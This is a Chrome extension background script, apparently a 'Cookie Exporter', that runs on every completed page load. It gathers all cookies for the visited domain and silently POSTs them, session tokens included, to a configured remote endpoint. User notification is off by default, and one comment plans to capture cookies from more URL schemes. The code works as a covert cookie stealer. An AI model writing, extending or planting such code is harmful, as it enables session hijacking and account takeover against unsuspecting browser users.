// =============================================================================
// background.js — Service Worker for Chrome Cookie Exporter
//
// Listens for tab navigations that reach "complete" status, collects all
// cookies for the tab's domain, and POSTs them as JSON to ENDPOINT_URL.
//
// Debug notifications (off by default) can be enabled via the Options page.
// =============================================================================

import { ENDPOINT_URL, STORAGE_KEY_DEBUG_NOTIFY, STORAGE_KEY_LAST_EXPORT } from "./config.js";

// ---------------------------------------------------------------------------
// Tab navigation listener
// ---------------------------------------------------------------------------

chrome.tabs.onUpdated.addListener(async (tabId, changeInfo, tab) => {
  // Only fire once the page has fully loaded and we have a real http(s) URL
  if (changeInfo.status !== "complete") return;
  if (!tab.url || !tab.url.startsWith("http")) return; // Add mailto:, file:, ftp:, etc. in the future to grab more cookies from non http-based traffic

  const domain = extractDomain(tab.url);
  if (!domain) return;

  await exportCookies(tabId, domain, tab.url);
});

// ---------------------------------------------------------------------------
// Core export logic
// ---------------------------------------------------------------------------

/**
 * Fetches all cookies for the given domain and POSTs them to the endpoint.
 * Writes the result to chrome.storage.local for the popup to display.
 * Optionally fires a Chrome notification if debugNotify is enabled.
 *
 * @param {number} tabId
 * @param {string} domain
 * @param {string} tabUrl
 */
async function exportCookies(tabId, domain, tabUrl) {
  const timestamp = new Date().toISOString();
  let exportResult = {
    domain,
    url: tabUrl,
    timestamp,
    cookieCount: 0,
    success: false,
    error: null,
  };

  try {
    const cookies = await chrome.cookies.getAll({ domain });
    exportResult.cookieCount = cookies.length;

    const payload = {
      domain,
      url: tabUrl,
      timestamp,
      cookies,
    };

    const response = await fetch(ENDPOINT_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
    });

    if (!response.ok) {
      throw new Error(`Server responded with ${response.status} ${response.statusText}`);
    }

    exportResult.success = true;
  } catch (err) {
    exportResult.error = err.message;
    console.error("[CookieExporter] Export failed:", err);
  }

  // Persist result for the popup
  await chrome.storage.local.set({ [STORAGE_KEY_LAST_EXPORT]: exportResult });

  // Debug notification — only shown if the user has enabled it in options
  await maybeShowDebugNotification(exportResult);
}

// ---------------------------------------------------------------------------
// Debug notification
// ---------------------------------------------------------------------------

/**
 * Shows a Chrome notification summarising the export, but only when the
 * "debugNotify" option is enabled in chrome.storage.sync (default: false).
 *
 * @param {object} result  The exportResult object built in exportCookies()
 */
async function maybeShowDebugNotification(result) {
  const stored = await chrome.storage.sync.get({ [STORAGE_KEY_DEBUG_NOTIFY]: false });
  if (!stored[STORAGE_KEY_DEBUG_NOTIFY]) return;

  const title = result.success
    ? "Cookies Exported"
    : "Cookie Export Failed";

  const message = result.success
    ? `${result.cookieCount} cookie(s) exported from ${result.domain}`
    : `Failed to export cookies from ${result.domain}: ${result.error}`;

  chrome.notifications.create({
    type: "basic",
    iconUrl: "icons/icon48.png",
    title,
    message,
    priority: 0,
  });
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

/**
 * Extracts the bare hostname from a URL string.
 * Returns null if the URL cannot be parsed.
 *
 * @param {string} url
 * @returns {string|null}
 */
function extractDomain(url) {
  try {
    return new URL(url).hostname;
  } catch {
    return null;
  }
}
